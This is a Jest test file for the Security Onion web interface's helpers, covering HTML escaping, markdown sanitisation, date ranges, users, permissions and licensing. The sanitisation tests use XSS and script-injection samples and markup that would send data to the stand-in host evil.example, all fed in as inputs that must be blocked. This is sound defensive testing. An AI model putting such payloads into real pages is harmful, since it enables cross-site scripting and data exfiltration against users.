// Copyright 2019 Jason Ertel (github.com/jertel).
// Copyright Security Onion Solutions LLC and/or licensed to Security Onion Solutions LLC under one
// or more contributor license agreements. Licensed under the Elastic License 2.0 as shown at
// https://securityonion.net/license; you may not use this file except in compliance with the
// Elastic License 2.0.

require('./test_common.js');

const app = global.getApp();
const _i18n = global.i18n.getLocalizedTranslations('en-US');
const origAppI18n = app.i18n;

// some tests replace these outright; undo so later tests see the real ones
afterEach(() => {
  delete document.getElementById;
  delete document.querySelector;
  app.i18n = origAppI18n;
});

test('escape', () => {
  expect(app.escape('')).toBe('');
  expect(app.escape('hello')).toBe('hello');
  expect(app.escape('hello "bob" the builder\\bricklayer')).toBe('hello \\\"bob\\\" the builder\\\\bricklayer');
  expect(app.escape(1234)).toBe(1234);
});

test('base64encode', () => {
  expect(app.base64encode('')).toBe('');
  expect(app.base64encode('hello')).toBe('aGVsbG8=');
});

test('processAncestors', () => {
  expect(app.processAncestors([])).toBe('');
  expect(app.processAncestors(['asdf1'])).toBe('asdf1');
  expect(app.processAncestors(['asdf1','asdf2','asdf3'])).toBe('asdf1\" OR process.entity_id:\"asdf2\" OR process.entity_id:\"asdf3');
});

test('replaceActionVar', () => {
  expect(app.replaceActionVar('test here', 'foo', 'bar', true)).toBe('test here');
  expect(app.replaceActionVar('test {bar} here', 'foo', 'bar', true)).toBe('test {bar} here');
  expect(app.replaceActionVar('test {foo} here', 'foo', 'bar', true)).toBe('test bar here');
  expect(app.replaceActionVar('test {foo} here', 'foo', 'sand bar', true)).toBe('test sand%20bar here');
  expect(app.replaceActionVar('test {foo|base64} here', 'foo', 'sand bar', true)).toBe('test c2FuZCBiYXI%3D here');
  expect(app.replaceActionVar('test {foo|escape} here', 'foo', 'sand "bar\\bad"', false)).toBe('test sand \\\"bar\\\\bad\\\" here');
  expect(app.replaceActionVar('test {foo|escape} here', 'foo', 'sand "bar\\bad"', true)).toBe('test sand%20%5C%22bar%5C%5Cbad%5C%22 here');
  expect(app.replaceActionVar('test {foo|escape|base64} here', 'foo', 'sand "bar\\bad"', false)).toBe('test c2FuZCBcImJhclxcYmFkXCI= here');
  expect(app.replaceActionVar('test {foo|escape|base64} here', 'foo', 'sand "bar\\bad"', true)).toBe('test c2FuZCBcImJhclxcYmFkXCI%3D here');
  expect(app.replaceActionVar('test {foo|processAncestors} here', 'foo', '', true)).toBe('test  here');
  expect(app.replaceActionVar('test {foo|processAncestors} here', 'foo', 'bar', true)).toBe('test bar here');
  expect(app.replaceActionVar('test {foo|processAncestors} here', 'foo', ['asdf1','asdf2','asdf3'], true)).toBe('test asdf1%22%20OR%20process.entity_id%3A%22asdf2%22%20OR%20process.entity_id%3A%22asdf3 here');
  expect(app.replaceActionVar('test {foo} here', 'foo', null, true)).toBe('test {foo} here');
  expect(app.replaceActionVar('test {foo} here', 'foo', undefined, true)).toBe('test {foo} here');
});

test('escapeHtml', () => {
  expect(app.escapeHtml('<img src=x onerror=alert(1)> a & b')).toBe('&lt;img src=x onerror=alert(1)&gt; a &amp; b');
  expect(app.escapeHtml(`"quoted" and 'single'`)).toBe('&quot;quoted&quot; and &#39;single&#39;');
  expect(app.escapeHtml('')).toBe('');
  expect(app.escapeHtml(null)).toBe('');
});

test('escapeHtml and unescapeHtml round-trip', () => {
  const raw = `Error: <nil> & "quoted" > it's done`;
  expect(app.unescapeHtml(app.escapeHtml(raw))).toBe(raw);
});

test('unescapeHtml decodes ampersands last', () => {
  expect(app.unescapeHtml('&amp;lt;not a tag&amp;gt;')).toBe('&lt;not a tag&gt;');
  expect(app.unescapeHtml(null)).toBe('');
});

test('stripHtml', () => {
  expect(app.stripHtml('<p>This is <strong>bold</strong> text with <a href="#">link</a></p>')).toBe('This is bold text with link');
  expect(app.stripHtml('This is plain text')).toBe('This is plain text');
  expect(app.stripHtml(null)).toBe('');
});

test('formatMarkdown', () => {
  expect(app.formatMarkdown('```code```')).toBe('<p><code>code</code></p>\n');
  expect(app.formatMarkdown('<scripts src="https://somebad.place"></script>bad')).toBe('<p>bad</p>\n');
});

test('formatMarkdownWrapsTables', () => {
  const html = app.formatMarkdown('| a | b |\n| --- | --- |\n| 1 | 2 |');
  expect(html).toContain('<div class="markdown-table-scroll" tabindex="0" role="region"');
  expect(html).toContain('aria-label="Scrollable table"');
  expect(html).toContain('<table>');
});

test('wrapScrollableTables', () => {
  expect(app.wrapScrollableTables('')).toBe('');
  expect(app.wrapScrollableTables(null)).toBe(null);
  expect(app.wrapScrollableTables('<p>no tables here</p>')).toBe('<p>no tables here</p>');

  const wrapped = app.wrapScrollableTables('<p>a</p><table><tbody><tr><td>1</td></tr></tbody></table><table><tbody><tr><td>2</td></tr></tbody></table>');
  const root = document.createElement('div');
  root.innerHTML = wrapped;
  expect(root.querySelectorAll('.markdown-table-scroll').length).toBe(2);
  // Tables keep their semantics; only the wrapper scrolls.
  expect(root.querySelectorAll('.markdown-table-scroll > table').length).toBe(2);
  const wrapper = root.querySelector('.markdown-table-scroll');
  expect(wrapper.getAttribute('tabindex')).toBe('0');
  expect(wrapper.getAttribute('role')).toBe('region');
  expect(wrapper.getAttribute('aria-label')).toBe(app.i18n.ariaScrollableTable);

  // Re-processing already-wrapped markup is a no-op.
  expect(app.wrapScrollableTables(wrapped)).toBe(wrapped);
});

test('formatMarkdown does not load external resources', () => {
  const html = app.formatMarkdown('![x](https://evil.example/leak?d=secret) [link](https://evil.example/page)');
  const root = document.createElement('div');
  root.innerHTML = html;

  expect(root.querySelector('img')).toBeNull();
  const links = root.querySelectorAll('a');
  expect(links[0].getAttribute('href')).toBe('https://evil.example/leak?d=secret');
  expect(links[0].textContent).toBe('External image not loaded: https://evil.example/leak?d=secret');
  expect(links[1].getAttribute('rel')).toBe('noopener noreferrer');
  expect(links[1].getAttribute('target')).toBe('_blank');

  expect(app.formatMarkdown('![x](https://evil.example/a)', true)).not.toContain('<img');
});

test('formatMarkdown loads external images only in authored text the admin allows', () => {
  const markdown = '![x](https://intranet.example/a.png)';
  const params = app.parameters;
  try {
    app.parameters = { allowExternalMarkdownImages: false };
    expect(app.formatMarkdown(markdown, false, true)).not.toContain('<img');

    app.parameters = { allowExternalMarkdownImages: true };
    expect(app.formatMarkdown(markdown, false, true)).toContain('<img src="https://intranet.example/a.png"');
    expect(app.formatMarkdown(markdown, true, true)).toContain('<img src="https://intranet.example/a.png"');
    expect(app.formatMarkdown(markdown)).not.toContain('<img');
    expect(app.formatMarkdownMermaid(markdown)).not.toContain('<img');
  } finally {
    app.parameters = params;
  }
});

test('sanitizeMarkdownHtml', () => {
  expect(app.sanitizeMarkdownHtml('')).toBe('');
  expect(app.sanitizeMarkdownHtml(null)).toBe('');

  const blocked = [
    '<img srcset="https://evil.example/a 1x">',
    '<div style="background:url(https://evil.example/b)">x</div>',
    '<video poster="https://evil.example/c" src="https://evil.example/d"></video>',
    '<audio src="https://evil.example/e"></audio>',
    '<picture><source srcset="https://evil.example/f"></picture>',
    '<input type="image" src="https://evil.example/g">',
    '<table background="https://evil.example/h"><tbody><tr><td>x</td></tr></tbody></table>',
    '<svg><image href="https://evil.example/i"></image></svg>',
    '<a href="/x" ping="https://evil.example/j">x</a>',
    '<img src="https://evil.example:bad">',
  ];
  blocked.forEach(html => {
    const root = document.createElement('div');
    root.innerHTML = app.sanitizeMarkdownHtml(html);
    expect(root.querySelector('img[src], video, audio, source, input, svg, [style], [srcset], [background], [poster], [ping]')).toBeNull();
  });

  const kept = [
    '<img src="images/logo.svg">',
    '<img src="data:image/png;base64,AAAA">',
    '<pre class="mermaid">graph TD\nA</pre>',
    '<table><thead><tr><th align="center">h</th></tr></thead></table>',
  ];
  kept.forEach(html => expect(app.sanitizeMarkdownHtml(html)).toBe(html));

  expect(app.sanitizeMarkdownHtml('<a href="/x">x</a>')).toBe('<a href="/x">x</a>');
});

test('formatMarkdownSanitizesTables', () => {
  // Wrapping happens after sanitization, so unsafe markup around a table is still stripped.
  const html = app.formatMarkdown('| a |\n| --- |\n| 1 |\n\n<p onclick="evil()">x</p><script>evil()</script>');
  expect(html).toContain('markdown-table-scroll');
  expect(html).not.toContain('onclick');
  expect(html).not.toContain('<script>');
});

test('formatHours', () => {
  expect(app.formatHours(null)).toBe("0.00");
  expect(app.formatHours(undefined)).toBe("0.00");
  expect(app.formatHours("")).toBe("0.00");
  expect(app.formatHours(0)).toBe("0.00");
  expect(app.formatHours(false)).toBe("0.00");
  expect(app.formatHours(1)).toBe("1.00");
  expect(app.formatHours(1.0)).toBe("1.00");
  expect(app.formatHours(10.14)).toBe("10.14");
});

test('formatLongDuration', () => {
  expect(app.formatLongDuration(29000)).toBe("0m");
  expect(app.formatLongDuration(300000)).toBe("5m");
  expect(app.formatLongDuration(290000)).toBe("5m");
  expect(app.formatLongDuration(3600000)).toBe("1.0h");
  expect(app.formatLongDuration(3960000)).toBe("1.1h");
  expect(app.formatLongDuration(86400000)).toBe("1.0d");
  expect(app.formatLongDuration(95040000)).toBe("1.1d");
});

test('formatDecimals', () => {
  expect(app.formatDecimal1(null)).toBe("0.0");
  expect(app.formatDecimal2(null)).toBe("0.00");
  expect(app.formatDecimal1(undefined)).toBe("0.0");
  expect(app.formatDecimal2(undefined)).toBe("0.00");
  expect(app.formatDecimal1("")).toBe("0.0");
  expect(app.formatDecimal2("")).toBe("0.00");
  expect(app.formatDecimal1(0)).toBe("0.0");
  expect(app.formatDecimal2(0)).toBe("0.00");
  expect(app.formatDecimal1(10.1445)).toBe("10.1");
  expect(app.formatDecimal2(10.1445)).toBe("10.14");
});

test('formatCount', () => {
  expect(app.formatCount(null)).toBe("0");
  expect(app.formatCount(123)).toBe("123");
  expect(app.formatCount(1234)).toBe("1,234");
});

test('formatCountMK', () => {
  expect(app.formatCountMK(null)).toBe('0');
  expect(app.formatCountMK(1000000)).toBe('1.0m');
  expect(app.formatCountMK(1240000)).toBe('1.2m');
  expect(app.formatCountMK(900000)).toBe('900.0k');
  expect(app.formatCountMK(456456)).toBe('456.5k');
  expect(app.formatCountMK(999)).toBe('999');
  expect(app.formatCountMK(0)).toBe('0');
});

test('formatStringArray', () => {
  expect(app.formatStringArray(['hi','there','foo'])).toBe('hi, there, foo');
  expect(app.formatStringArray(['hi','there'])).toBe('hi, there');
  expect(app.formatStringArray(['hi'])).toBe('hi');
  expect(app.formatStringArray([])).toBe('');
});

describe('date ranges honor the chosen zone, not the browser zone', () => {
  // Browser in US/Eastern at 11:34 local, which is 16:34 UTC.
  beforeEach(() => {
    moment.tz.setDefault('America/New_York');
    jest.useFakeTimers().setSystemTime(new Date('2026-12-16T16:34:00.000Z'));
  });

  afterEach(() => {
    jest.useRealTimers();
    moment.tz.setDefault('UTC');
  });

  test('relative range ends now in the chosen zone', () => {
    const start = app.getDateRangeStart('', 'UTC', 24, 'hours');
    const end = app.getDateRangeEnd('', 'UTC');
    expect(start.format(app.i18n.timePickerFormat)).toBe('2026/12/15 04:34:00 PM');
    expect(end.format(app.i18n.timePickerFormat)).toBe('2026/12/16 04:34:00 PM');
    expect(end.toISOString()).toBe('2026-12-16T16:34:00.000Z');
  });

  test('relative range supports each unit', () => {
    const start = unit => app.getDateRangeStart('', 'Asia/Tokyo', 2, unit).toISOString();
    expect(start('seconds')).toBe('2026-12-16T16:33:58.000Z');
    expect(start('minutes')).toBe('2026-12-16T16:32:00.000Z');
    expect(start('hours')).toBe('2026-12-16T14:34:00.000Z');
    expect(start('days')).toBe('2026-12-14T16:34:00.000Z');
    expect(start('weeks')).toBe('2026-12-02T16:34:00.000Z');
    expect(start('months')).toBe('2026-10-16T16:34:00.000Z');
  });

  test('relative range with an unknown unit raises an error', () => {
    const showError = jest.spyOn(app, 'showError').mockImplementation(() => {});
    expect(() => app.getDateRangeStart('', 'UTC', 24, undefined)).toThrow(app.i18n.relativeTimeUnitInvalid);
    expect(showError).toHaveBeenCalledWith(app.i18n.relativeTimeUnitInvalid);
    showError.mockRestore();
  });

  test('absolute range is read as wall-clock time in the chosen zone', () => {
    const range = '2026/12/16 01:00:00 AM - 2026/12/16 11:34:00 AM';
    expect(app.getDateRangeStart(range, 'UTC', 24, 'hours').toISOString()).toBe('2026-12-16T01:00:00.000Z');
    expect(app.getDateRangeEnd(range, 'UTC').toISOString()).toBe('2026-12-16T11:34:00.000Z');
    expect(app.getDateRangeEnd(range, 'Asia/Tokyo').toISOString()).toBe('2026-12-16T02:34:00.000Z');
    expect(app.getDateRangeEnd(range, 'UTC').format(app.i18n.timePickerFormat)).toBe('2026/12/16 11:34:00 AM');
  });

  test('malformed range is treated as relative', () => {
    expect(app.getDateRangeStart('invalid range', 'UTC', 1, 'hours').toISOString()).toBe('2026-12-16T15:34:00.000Z');
    expect(app.getDateRangeEnd('invalid range', 'UTC').toISOString()).toBe('2026-12-16T16:34:00.000Z');
  });

  test('link range queries carry the range text and its zone', () => {
    expect(app.getDateRangeQuery('2026-12-16T15:00:00.000Z', new Date('2026-12-16T16:00:00.000Z'), 'Asia/Tokyo'))
      .toStrictEqual({ t: '2026/12/17 12:00:00 AM - 2026/12/17 01:00:00 AM', z: 'Asia/Tokyo' });
    expect(app.getLastHourRangeQuery('UTC'))
      .toStrictEqual({ t: '2026/12/16 03:34:00 PM - 2026/12/16 04:34:00 PM', z: 'UTC' });
    expect(app.dateToRangeQuery('2026-12-16T16:34:00.000Z', 'UTC'))
      .toStrictEqual({ t: '2026/12/16 04:33:59 PM - 2026/12/16 04:34:01 PM', z: 'UTC' });
  });

  test('getZone returns the saved zone, else the browser zone', () => {
    localStorage.removeItem('timezone');
    expect(app.getZone()).toBe(moment.tz.guess());
    localStorage['timezone'] = 'Asia/Tokyo';
    expect(app.getZone()).toBe('Asia/Tokyo');
    localStorage.removeItem('timezone');
  });

  test('picker preselects use days in the chosen zone', () => {
    // 16:34 UTC on the 16th is already 01:34 on the 17th in Tokyo.
    const tokyo = app.generateDatePickerPreselects('Asia/Tokyo');
    expect(tokyo[app.i18n.datePreselectToday][0].format()).toBe('2026-12-17T00:00:00+09:00');
    expect(tokyo[app.i18n.datePreselectToday][1].format()).toBe('2026-12-17T23:59:59+09:00');
    expect(tokyo[app.i18n.datePreselectYesterday][0].format()).toBe('2026-12-16T00:00:00+09:00');
    expect(tokyo[app.i18n.datePreselect3dToNow][0].format()).toBe('2026-12-14T01:34:00+09:00');
    expect(tokyo[app.i18n.datePreselect3dToNow][1].format()).toBe('2026-12-17T01:34:00+09:00');

    const utc = app.generateDatePickerPreselects('UTC');
    expect(utc[app.i18n.datePreselectToday][0].format()).toBe('2026-12-16T00:00:00Z');
  });
});

test('generateDatePickerPreselects', () => {
  const preselects = app.generateDatePickerPreselects('UTC');
  expect(preselects[app.i18n.datePreselectToday].length).toBe(2);
  expect(preselects[app.i18n.datePreselectYesterday].length).toBe(2);
  expect(preselects[app.i18n.datePreselectThisWeek].length).toBe(2);
  expect(preselects[app.i18n.datePreselectLastWeek].length).toBe(2);
  expect(preselects[app.i18n.datePreselectThisMonth].length).toBe(2);
  expect(preselects[app.i18n.datePreselectLastMonth].length).toBe(2);
  expect(preselects[app.i18n.datePreselectPrevious3d].length).toBe(2);
  expect(preselects[app.i18n.datePreselectPrevious4d].length).toBe(2);
  expect(preselects[app.i18n.datePreselectPrevious7d].length).toBe(2);
  expect(preselects[app.i18n.datePreselectPrevious30d].length).toBe(2);
  expect(preselects[app.i18n.datePreselect3dToNow].length).toBe(2);
  expect(preselects[app.i18n.datePreselect4dToNow].length).toBe(2);
  expect(preselects[app.i18n.datePreselect7dToNow].length).toBe(2);
  expect(preselects[app.i18n.datePreselect30dToNow].length).toBe(2);
});

test('populateUserDetailsEmpty', async () => {
  const obj = {};
  await app.populateUserDetails(obj, "userId", "owner")
  expect(obj.owner).toBe(undefined);
});

test('populateUserDetailsNonEmptyNoUser', async () => {
  const obj = {userId:'123'}
  app.users = [{id:'111',email:'hi@there.net'}];
  app.usersLoadedTime = new Date().time;
  await app.populateUserDetails(obj, "userId", "owner")
  expect(obj.owner).toBe("123");
});

test('populateUserDetails', async () => {
  const obj = {userId:'123'};
  app.users = [{id:'123',email:'hi@there.net'}];
  app.usersLoadedTime = new Date().time;
  await app.populateUserDetails(obj, "userId", "owner")
  expect(obj.owner).toBe('hi@there.net');

  delete obj.owner;
  obj.owner = global.Vue.ref(null);

  await app.populateUserDetails(obj, "userId", "owner")
  expect(obj.owner.value).toBe('hi@there.net');
});

test('populateUserDetailsSystem', async () => {
  let obj = {userId:'00000000-0000-0000-0000-000000000000'};
  app.users = [{id:'123',email:'hi@there.net'}];
  app.usersLoadedTime = new Date().time;
  await app.populateUserDetails(obj, "userId", "owner")
  expect(obj.owner).toBe(app.i18n.systemUser);

  obj = {userId:'00000000-0000-0000-0000-000000000001'};
  app.users = [{id:'123',email:'hi@there.net'}];
  app.usersLoadedTime = new Date().time;
  await app.populateUserDetails(obj, "userId", "owner")
  expect(obj.owner).toBe(app.i18n.agentUser);
});

test('populateUserDetailsAgent', async () => {
  const obj = {userId:'agent'};
  app.users = [{id:'123',email:'hi@there.net'}];
  app.usersLoadedTime = new Date().time;
  await app.populateUserDetails(obj, "userId", "owner")
  expect(obj.owner).toBe(app.i18n.agentUser);
});

test('getSpecialUser', () => {
  expect(app.getSpecialUser('00000000-0000-0000-0000-000000000000').email).toBe(app.i18n.systemUser);
  expect(app.getSpecialUser('00000000-0000-0000-0000-000000000001').email).toBe(app.i18n.agentUser);
  expect(app.getSpecialUser('agent').email).toBe(app.i18n.agentUser);
  expect(app.getSpecialUser('12345678-1234-1234-1234-123456789012')).toBe(null);
  expect(app.getSpecialUser(null)).toBe(null);
});

test('getUserById resolves special users without fetching or caching them', async () => {
  app.users = [];
  app.getAllUsers = jest.fn();
  const user = await app.getUserById('00000000-0000-0000-0000-000000000000');
  expect(user.email).toBe(app.i18n.systemUser);
  expect(app.getAllUsers).not.toHaveBeenCalled();
  expect(app.users.length).toBe(0);
});

test('getUserByIdViaCache resolves special users', () => {
  app.users = [];
  expect(app.getUserByIdViaCache('00000000-0000-0000-0000-000000000001').email).toBe(app.i18n.agentUser);
  expect(app.getUserByIdViaCache('123')).toBe(null);
});

test('getUserDisplayName', () => {
  expect(app.getUserDisplayName(null)).toBe("");
  expect(app.getUserDisplayName({email: 'test@so.net'})).toBe('test@so.net');
});

test('pickUserInfo', () => {
  app.users = [{id:'123', email:'test@so.net'}];
  app.usersLoadedTime = new Date().time;
  // Field doesn't end in _by
  expect(app.pickUserInfo('user', '123')).toBe(null);
  // Field ends in _by, user found
  expect(app.pickUserInfo('acknowledged_by', '123')).toBe('test@so.net');
  // Field ends in _by, user not found
  expect(app.pickUserInfo('acknowledged_by', '456')).toBe(null);
});

test('tryResolveAlias', () => {
  app.ip2host = {'1.2.3.4': ['host1']};
  app.users = [{id:'123', email:'test@so.net'}];
  app.usersLoadedTime = new Date().time;
  app.i18n.some_author = "Localized Author";

  // IP alias
  expect(app.tryResolveAlias('source.ip', '1.2.3.4')).toBe('host1');
  // Detection author localization
  expect(app.tryResolveAlias('detection.author', 'some_author')).toBe('Localized Author');
  // User info via pickUserInfo
  expect(app.tryResolveAlias('escalated_by', '123')).toBe('test@so.net');
  // No match
  expect(app.tryResolveAlias('something', 'else')).toBe(null);
});

test('isUserAdmin', async () => {
  var user = {id:'123',email:'hi@there.net',roles:['nope', 'peon']};
  app.user = user;
  expect(app.isUserAdmin(user)).toBe(false);
  expect(app.isUserAdmin()).toBe(false);

  user.roles.push("superuser");
  expect(app.isUserAdmin(user)).toBe(true);
  expect(app.isUserAdmin()).toBe(true);
});

test('Onion AI permissions mirror the built-in roles', () => {
  const role = (r) => ({ id: '123', roles: [r] });
  for (const r of ['analyst', 'auditor', 'superuser']) {
    expect(app.canReadOnionAi(role(r))).toBe(true, r);
  }
  for (const r of ['limited-analyst', 'limited-auditor']) {
    expect(app.canReadOnionAi(role(r))).toBe(false, r);
  }
  for (const r of ['analyst', 'superuser']) {
    expect(app.canWriteOnionAi(role(r))).toBe(true, r);
  }
  for (const r of ['auditor', 'limited-analyst', 'limited-auditor']) {
    expect(app.canWriteOnionAi(role(r))).toBe(false, r);
  }
});

test('isMyUser', () => {
  app.user = null;
  expect(app.isMyUser()).toBe(false);
  var user = {id:'123',email:'hi@there.net',roles:['nope', 'peon']};
  expect(app.isMyUser(user)).toBe(false);
  app.user = user;
  expect(app.isMyUser(user)).toBe(true);
  expect(app.isMyUser()).toBe(false);
});

test('userHasPerm', () => {
  expect(app.userHasPerm('config/write')).toBe(false);

  app.permissions = ['cases/read', 'config/write'];
  expect(app.userHasPerm('config/write')).toBe(true);
  expect(app.userHasPerm('config/read')).toBe(false);
  app.permissions = [];
});

test('loadServerSettings', async () => {
  app.subgrids = [];
  app.gridInfo = {};
  const fakeInfo = {
    srvToken: 'xyz',
    version: 'myVersion',
    license: 'myLicense',
    parameters: {
      webSocketTimeoutMs: 456,
      apiTimeoutMs: 123,
      cacheExpirationMs: 789,
      tipTimeoutMs: 222,
      tools: [{"name": "tool1"},{"name": "tool2"}],
      inactiveTools: ['tool2'],
      casesEnabled: true,
      detectionsEnabled: true,
    },
    elasticVersion: 'myElasticVersion',
    timezones: ['UTC'],
    userId: 'myUserId',
    assistantStatus: 'fault',
    permissions: ['cases/read', 'config/write'],
  };

  let permittedInCallback = null;
  app.parameterSection = 'casesEnabled';
  app.parameterCallback = () => {
    permittedInCallback = app.userHasPerm('config/write');
  };

  expect(app.casesEnabled).toBe(false);
  const faviconSpy = jest.spyOn(app, 'setFavicon');
  expect(app.detectionsEnabled).toBe(false);
  const getElementByIdMock = global.document.getElementById = jest.fn().mockReturnValueOnce(true);
  resetPapi();
  const mock = mockPapi("get", {data: fakeInfo});
  const showErrorMock = mockShowError(true);
  await app.loadServerSettings();
  expect(mock).toHaveBeenCalledWith('info', {"params": {"gridId": ""}});
  expect(showErrorMock).toHaveBeenCalledTimes(0);
  expect(app.version).toBe('myVersion');
  expect(app.license).toBe('myLicense');
  expect(app.elasticVersion).toBe('myElasticVersion');
  expect(app.timezones[0]).toBe('UTC');
  expect(app.wsConnectionTimeout).toBe(456);
  expect(app.connectionTimeout).toBe(123);
  expect(app.cacheRefreshIntervalMs).toBe(789);
  expect(app.tipTimeout).toBe(222);
  expect(app.tools[0].name).toBe('tool1');
  expect(app.tools[0].enabled).toBe(true);
  expect(app.tools[1].name).toBe('tool2');
  expect(app.tools[1].enabled).toBe(false);
  expect(app.casesEnabled).toBe(true);
  expect(app.detectionsEnabled).toBe(true);
  expect(app.papi.defaults.headers.common['X-Srv-Token']).toBe('xyz');
  expect(app.gridInfo['']).toBe(fakeInfo);
  expect(app.assistantStatus).toBe('fault');
  expect(faviconSpy).toHaveBeenCalled();
  faviconSpy.mockRestore();
  expect(permittedInCallback).toBe(true);

  global.document.getElementById = jest.fn().mockReturnValueOnce(true);
  app.loadServerSettingsTime = 0;
  resetPapi();
  mockPapi("get", {data: {...fakeInfo, permissions: ['cases/read', 'config/read']}});
  await app.loadServerSettings(true);
  expect(app.userHasPerm('config/write')).toBe(false);
  expect(app.userHasPerm('config/read')).toBe(true);
  app.permissions = [];
  app.assistantStatus = null;
});

test('a failed background info refresh keeps the permission list', async () => {
  app.permissions = ['automations/read', 'assistant/read'];
  app.loadServerSettingsTime = 0;
  global.document.getElementById = jest.fn().mockReturnValueOnce(true);
  resetPapi();
  const get = mockPapi("get", null, new Error('boom'));

  await app.loadServerSettings(true);

  expect(get).toHaveBeenCalled();
  expect(app.permissions).toEqual(['automations/read', 'assistant/read']);
  expect(app.userHasPerm('automations/read')).toBe(true);
  app.permissions = [];
});

test('localizeMessage', () => {
  expect(app.localizeMessage(null)).toBe("");
  expect(app.localizeMessage('create')).toBe("Create");
  expect(app.localizeMessage('"quoted message"')).toBe("quoted message");
  expect(app.localizeMessage('"error with quotes"')).toBe("error with quotes");
  expect(app.localizeMessage('no quotes')).toBe("no quotes");
  expect(app.localizeMessage('"single quote"')).toBe("single quote");
});

test('localizeMessageWithArgs', () => {
  expect(app.localizeMessage('Hello {name}', {name: 'World'})).toBe('Hello World');
  expect(app.localizeMessage('Hello {name}, you have {count} messages', {name: 'John', count: 5})).toBe('Hello John, you have 5 messages');
  expect(app.localizeMessage('No placeholders')).toBe('No placeholders');
  expect(app.localizeMessage('Missing {missing}', {name: 'World'})).toBe('Missing {missing}');
  expect(app.localizeMessage('Hello {name}', null)).toBe('Hello {name}');
  expect(app.localizeMessage('Hello {name}', {})).toBe('Hello {name}');
  expect(app.localizeMessage('Hello {name}', {name: null})).toBe('Hello null');
  expect(app.localizeMessage('Hello {name}', {name: undefined})).toBe('Hello {name}');
  expect(app.localizeMessage('Hello {name} {name}', {name: 'World'})).toBe('Hello World World');
});

test('truncate', () => {
  expect(app.truncate("short", 10)).toBe("short");
  expect(app.truncate("atthelimit!", 10)).toBe("atthelimit!");
  expect(app.truncate("atthelimit!!", 10)).toBe("atthelimit!!");
  expect(app.truncate("atthelimit!!!", 10)).toBe("atthelimit!!!");
  expect(app.truncate("much longer value", 10)).toBe("much...value");
});

test('localSettings', () => {
	app.toolbar = true;
	app.saveLocalSettings();
	app.toolbar = null;
	app.loadLocalSettings();
	expect(app.toolbar).toBe(true);
});

test('maximize', () => {
	const element = document.createElement('div');
	element.style.width = '12px';
	element.style.height = '13px';

	const cancelMock = jest.fn();
	expect(app.isMaximized()).toBe(false);

	app.maximize(element, cancelMock);

	expect(app.isMaximized()).toBe(true);
	expect(app.maximizedOrigWidth).toBe("12px");
	expect(app.maximizedOrigHeight).toBe("13px");
	expect(element.classList).toContain('maximized');
	expect(document.documentElement.classList).toContain('maximized-bg');

	app.unmaximize(true);

	expect(app.isMaximized()).toBe(false);
	expect(app.maximizedCancelFn).toBeNull();
	expect(cancelMock).toHaveBeenCalledTimes(1);
	expect(element.classList).not.toContain('maximized');
	expect(document.documentElement.classList).not.toContain('maximized-bg');

	// Maximize again
	app.maximize(element);

	expect(app.isMaximized()).toBe(true);

	app.unmaximize(false);

	expect(app.isMaximized()).toBe(false);

	// should still only have been called once
	expect(cancelMock).toHaveBeenCalledTimes(1);

	expect(app.maximizedCancelFn).toBeNull();
	expect(element.classList).not.toContain('maximized');
	expect(document.documentElement.classList).not.toContain('maximized-bg');
});

test('getUsers', async () => {
	const fakeUsers = [{ status: ''}, {status: 'locked'}];
	var mock = mockPapi("get", {data: fakeUsers});
  const showErrorMock = mockShowError(true);

  const users = await app.getUsers();

  expect(mock).toHaveBeenCalledWith('users/');
  expect(showErrorMock).toHaveBeenCalledTimes(0);
  expect(users.length).toBe(2);

	mock = mockPapi("get", {data: fakeUsers});
  const activeUsers = await app.getActiveUsers();

  expect(mock).toHaveBeenCalledTimes(2);
  expect(showErrorMock).toHaveBeenCalledTimes(0);
  expect(activeUsers.length).toBe(1);
});

test('setFavicon', () => {
  var svg_icon = {};
  var png_icon = {};
  svg_icon.href = "https://somehost.com/so.svg";
  png_icon.href = "https://somehost.com/so.png";

  var mock = jest.fn();
  mock.mockImplementation((path) => {
    if (path.indexOf("png") != -1) {
      return png_icon;
    }
    return svg_icon;
  });
  global.document.querySelector = mock;

  // Should be no change
  app.connected = true;
  app.setFavicon();
  expect(svg_icon.href).toBe("https://somehost.com/so.svg");
  expect(png_icon.href).toBe("https://somehost.com/so.png");

  // Needs attention
  app.connected = false;
  app.setFavicon();
  expect(svg_icon.href).toBe("https://somehost.com/so-attention.svg");
  expect(png_icon.href).toBe("https://somehost.com/so-attention.png");

  // Repeat the tests but with a hyphen in the hostname.
  svg_icon.href = "https://some-host.com/so.svg";
  png_icon.href = "https://some-host.com/so.png";

  // Should be no change
  app.connected = true;
  app.setFavicon();
  expect(svg_icon.href).toBe("https://some-host.com/so.svg");
  expect(png_icon.href).toBe("https://some-host.com/so.png");

  // Needs attention and host has hyphen
  app.connected = false;
  app.setFavicon();
  expect(svg_icon.href).toBe("https://some-host.com/so-attention.svg");
  expect(png_icon.href).toBe("https://some-host.com/so-attention.png");

  // Repeat the tests but with a hyphen in the hostname AND dark mode
  var darkMock = jest.fn();
  darkMock.mockImplementation((pattern) => { return { matches: true }; });
  global.window.matchMedia = darkMock;
  svg_icon.href = "https://some-host.com/so.svg";
  png_icon.href = "https://some-host.com/so.png";

  // Should be no change
  app.connected = true;
  app.setFavicon();
  expect(svg_icon.href).toBe("https://some-host.com/so-dark.svg");
  expect(png_icon.href).toBe("https://some-host.com/so-dark.png");

  // Needs attention and host has hyphen
  app.connected = false;
  app.setFavicon();
  expect(svg_icon.href).toBe("https://some-host.com/so-dark-attention.svg");
  expect(png_icon.href).toBe("https://some-host.com/so-dark-attention.png");
});

test('isLicenseUnprovisioned', () => {
  app.licenseStatus = null;
  expect(app.isLicenseUnprovisioned()).toBe(true);

  app.licenseStatus = "unprovisioned";
  expect(app.isLicenseUnprovisioned()).toBe(true);

  app.licenseStatus = "active";
  expect(app.isLicenseUnprovisioned()).toBe(false);
});

test('isLicensed', () => {
  app.licenseKey = null;
  app.licenseStatus = null;
  expect(app.isLicensed('foo')).toBe(false);

  app.licenseKey = { features: [] };
  app.licenseStatus = "unprovisioned";
  expect(app.isLicensed('foo')).toBe(false);

  app.licenseKey = { features: [] };
  app.licenseStatus = "active";
  expect(app.isLicensed('foo')).toBe(true);

  app.licenseKey = { features: ['bar'] };
  app.licenseStatus = "active";
  expect(app.isLicensed('foo')).toBe(false);

  app.licenseKey = { features: ['bar','foo'] };
  app.licenseStatus = "active";
  expect(app.isLicensed('foo')).toBe(true);
});

test('colorLicenseStatus', () => {
  app.licenseKey = { name: 'Security Onion Pro' };
  expect(app.colorLicenseStatus('foo')).toBe('info');
  expect(app.colorLicenseStatus(null)).toBe('info');
  expect(app.colorLicenseStatus("active")).toBe('success');

